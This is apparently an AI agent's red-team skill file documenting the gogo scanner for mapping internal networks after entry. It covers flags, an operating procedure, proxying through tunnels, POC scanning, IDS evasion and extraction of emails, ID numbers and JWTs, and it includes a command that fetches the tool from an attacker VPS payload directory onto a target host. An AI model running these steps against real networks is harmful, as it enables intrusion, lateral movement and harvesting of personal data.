---
name: gogo-intranet
description: gogo v2.15.0 high-performance internal scanning engine: smart/supersmart modes, active plus passive fingerprinting, key-information extraction (title/cert/JWT/email/ID number), nuclei-template POCs, and controllable low-noise packet output
whenToUse: After entering the internal network, to map large segments (/16, /12) quickly, obtain fingerprints and key information, and send as few packets as possible
role: internal
enabled: true
---

# gogo (internal mapping and fingerprinting engine)

`gogo` is a **high-concurrency, low-noise, highly configurable mapping engine** by ChainReactions, built for red-team internal scenarios:
minimum-packet principle, active plus passive fingerprinting, key-information extraction, a kernel-level POC engine (neutron, nuclei-template compatible),
and DSL/workflow customization. **Spread the surface with gogo first, then hit entry points with fscan.**

## Division of labour with fscan

| | gogo | fscan |
| --- | --- | --- |
| Strengths | large-segment mapping, fingerprints, information extraction, controllable packet output | weak-credential brute force, unauthenticated access, high-risk vulnerabilities, exploitation |
| Default noise | low (`--opsec`, tunable threads/timeouts) | high (600 threads + brute force + POC all on) |
| Output | `.dat` (deflate JSON Lines) plus formatted output | txt/json/csv |
| Typical use | `gogo -i 10.0.0.0/8 -m ss --ping -p top2,win,db --af` | `fscan -h 10.0.0.0/24 -nobr -nopoc` |

## Binaries

```
local: $DSH_HOME/redteam/toolkit/gogo/gogo                (v2.15.0, 4.3MB, 3138 fingerprints built in)
       $DSH_HOME/redteam/toolkit/gogo/gogo_windows_amd64.exe
       $DSH_HOME/redteam/toolkit/gogo/gogo_linux_arm64
VPS  : http://<VPS_IP>:9100/gogo                          (payload directory of skill vps-reverse-shell)
docs : https://chainreactors.github.io/wiki/gogo/
templ: https://github.com/chainreactors/templates

# jump to the jump host/target and run
curl -o gogo http://<VPS_IP>:9100/gogo && chmod +x gogo
```

The install script does not download gogo; place it at the main file path yourself. Windows and ARM files likewise must be added; on this platform only the main file above is used.

**Zero dependencies**: a single static binary with fingerprints and extraction rules built in; it even runs on Windows 2003. **No** extra config file is needed.

## Discipline

1. **Scope**: use `--exclude` / `--exclude-file` to exclude segments outside the authorized range; do not scan office networks or cloud metadata ranges.
2. **Reconnoitre before scanning**: `ip a; ip route; arp -a; cat /etc/hosts` — internal topology knowledge often saves half the scanning.
3. **OPSEC**: add `--opsec` in sensitive environments, clamp threads to `-t 200~500` and timeout to `-d 3`; on large segments `--ping` is mandatory first.
4. **Never `-p -` (all ports) across a large segment** — that is suicidal packet output; do `top2` first, then full ports on live hosts.

## Core concepts

### Port presets (the soul of this tool)

```bash
gogo -P port        # list every preset tag and its ports
```

Common tags: `top1`(80,443,8080) · `top2`(hundreds of common web/service ports) · `top3` · `common`(common internal) ·
`win`(135,137,445,3389,winrm,oxid) · `db` · `http` · `docker` · `oracle` · `smb` · `all`(everything)

```bash
p combinations: -p top2,win,db          # any comma combination
p ranges:       -p 1-1000               # interval
p everything:   -p -                    # equals 1-65535 (use with care)
p single:       -p 6379,mysql,12345
```

### Three scanning modes

| Mode | Flag | Suits |
| --- | --- | --- |
| default | (default) | single IP / small segment (within /24) |
| smart | `-m s` | /24~/16, A/B-segment probing plus heuristic expansion |
| supersmart | `-m ss` | large internal networks above /16; probe points first, then filter segments |
| sc | `-m sc` | a known target segment where finer port coverage is wanted |

```bash
gogo -i 192.168.1.0/24 -m s  --ping -p top2,win,db --af
gogo -i 10.0.0.0/8    -m ss --ping -p top2,win,db --af
```

### workflow (store complex commands as presets)

```bash
gogo -P workflow     # list every workflow
gogo -w 10           # equivalent to the 10.0.0.0/8 supersmart full flow (all ports)
gogo -w 172          # 172.16.0.0/12
gogo -w 192          # 192.168.0.0/16
gogo -w interc       # common internal /24 blocks (the 10/172/192 ranges)
gogo -w 10 -i 11.0.0.0/8 -p top2   # command-line flags override workflow values
```

## Flag cheat sheet (measured against v2.15.0 `-h`)

> **Multi-character long flags need double dashes**: `--ipp`, `--sp`, `--ef`, `--af`. Single dashes are only for one-character flags like `-i/-p/-m/-t/-d/-e/-v/-w/-F/-l/-L/-j`.

**Input**
```
-i/--ip   192.168.1.1/24,172.16.1.1/24   targets, several separated by commas
--exclude 10.0.0.1/24        --exclude-file <file>
-l <file> target list file        -L  read targets from stdin
-j <file> reuse a previous result (.dat) or an ip:port list and dig further     -J  read from stdin
```

**Output**
```
-f <file>        output file name         --path  output directory
-o <fmt>         console output format    -O <fmt>  file output format (jsonlines by default)
--af             auto-name the output file (.dat, deflate JSON Lines)
--hf             auto-name the hidden file   -C  disable compression      --tee  keep console output too
-q/--quiet       logs off, results only (always add when chaining other tools)
-F <file>        format an existing .dat result
--filter / --output-filter / --scan-filter   historical filter / live filter / early stop
```

**Smart scanning**
```
-m/--mod  default|s|ss|sc    scanning mode
--ping                       ICMP filter first (mandatory on large segments)
-n/--no                      smart scan only, skip the default scan
--sp   smart port probe (80 by default; icmp by default in ss mode)
--ipp  A/B-segment IP probe (1,254 by default)
```

**Performance and stealth**
```
-t/--thread <n>     concurrency (4000 by default on linux; 200~1000 recommended internally)
-d/--timeout <sec>  timeout (2 by default)
-D/--ssl-timeout    SSL timeout
--opsec             low-noise mode (turn on in sensitive environments)
-s/--spray          spray ports first (auto-enabled when port count >500)
--no-spray          force spraying off
```

**Fingerprints and extraction**
```
-v/--verbose         active fingerprinting (without it only passive fingerprints; less information but quieter)
--ff <file>          custom fingerprint library
--extract "<regex>"  custom extraction regex
gogo -P extract      show the built-in extraction rules (jwt / mail / idcard / phone / ip etc.)
```

**Vulnerabilities (neutron kernel)**
```
-e/--exploit         enable POC scanning (with -v it is written -ev)
-E <name>            name a template        --ef <file>  name a template file
--payload <s>        set the payload        --attack-type sniper|clusterbomb|pitchfork
```

**Proxy**
```
--proxy socks5://127.0.0.1:11111      # verified working; goes through a suo5 / ssh -D tunnel
```

## Standard operating procedure (SOP)

```bash
# 0) reconnoitre
ip a; ip route; arp -a; cat /etc/hosts /etc/resolv.conf

# 1) large-segment mapping (quiet, liveness first, results to file)
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af -t 500 -d 3

# 2) read the results (human-like)
./gogo -F ./.10.0.0.0_16_top2_win_db_ss_dat

# 3) full ports plus active fingerprints on live hosts
./gogo -i 10.0.1.0/24 -p - -v -t 1000 -d 3 --af

# 4) targeted POCs (only against targets with confirmed fingerprints)
./gogo -i 10.0.1.5,10.0.1.9 -p top2 -ev -E <template-name>

# 5) reuse the previous step's results and dig deeper (no re-scan)
./gogo -j ./step1.dat -p 1-65535 -v -e
```

### Mapping through a tunnel (the main internal route)

```bash
# prerequisite: socks5 built with skill suo5-tunnel, or ssh -D from vps-reverse-shell
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af \
       --proxy socks5://127.0.0.1:1080 -t 300 -d 5 -q

# verified: gogo --proxy socks5:// really sends traffic into the tunnel (scanning via the VPS reports the VPS's SSH fingerprint)
```

In tunnel scenarios drop `-t` below 300 and raise `-d` to 5, or the tunnel drops packets and yields false negatives.

## Recording results (mandatory)

gogo's `.dat` is compressed JSON Lines; format it first, then parse and record:

```bash
./gogo -F ./result.dat -o json -f result.json      # convert to JSON (measured structure below)
python3 tools/parse.py result.json
# parsing notes: the top level is {config, ip, data:[...]}; each entry has ip/port/protocol/status/frameworks/title/timing
```
```python
import json
d = json.load(open('result.json', encoding='utf-8'))
for it in d.get('data', []):
    fw = ','.join((it.get('frameworks') or {}).keys())
    print(it.get('ip'), it.get('port'), it.get('protocol'), fw, it.get('title'))
# measured single entry: {"ip":"10.0.0.5","port":"22","protocol":"tcp","status":"open",
#             "frameworks":{"ssh":{"name":"ssh","attributes":{"version":"10.3p1"}}},
#             "title":"SSH-2.0-OpenS","timing":26}
```

```bash
# recording discipline (same as fscan)
asset_add      { engagement, ip, port, service, title, source: "gogo", tags: [...] }
web_list       # the web-fingerprint skill fills in URL/title afterwards
vuln_add       { engagement, target, name, severity, evidence_ref }   # must carry evidence
```

**Note**: gogo's framework/fingerprint results go into the asset's `fingerprint` field; do not leave them in the terminal only.
Sensitive-information extraction results (emails/ID numbers/JWT) count as "bulk sensitive information" — record them with `vuln_add` (`evidence` states the actual count) and keep the evidence under `runs/`.

## Troubleshooting

| Symptom | Handling |
| --- | --- |
| Flag errors | long flags need double dashes (`--af`, not `-af`); `-P` accepts only `port/workflow/neutron/extract` |
| Result file not found | `--af` writes into **the binary's own directory**; add `--path` to choose the directory |
| A large segment returns almost nothing | `--ping` misses hosts that block ping; drop `--ping` or tune the probe with `--ipp` |
| Scanning too slow | raise `-t`, lower `-d`; switch `-p` to `top1`/`top2`; use `-m ss` on large segments |
| Noticed by IDS | `--opsec` + `-t 200` + `-d 3`; do not enable `-e`; never `-p -` |
| Many timeouts inside the tunnel | lower `-t`, raise `-d`; tunnel bandwidth is the bottleneck |
| Results without logs | `-q` (always add when chaining other tools) |

## Related skills

- `fscan-intranet`: brute force and exploitation once the surface is spread
- `suo5-tunnel`: WebShell → SOCKS5, giving gogo its `--proxy` entry
- `vps-reverse-shell`: tunnels and payload delivery
- `web-fingerprint` / `asset-correlation`: correlate gogo's results further into an asset graph
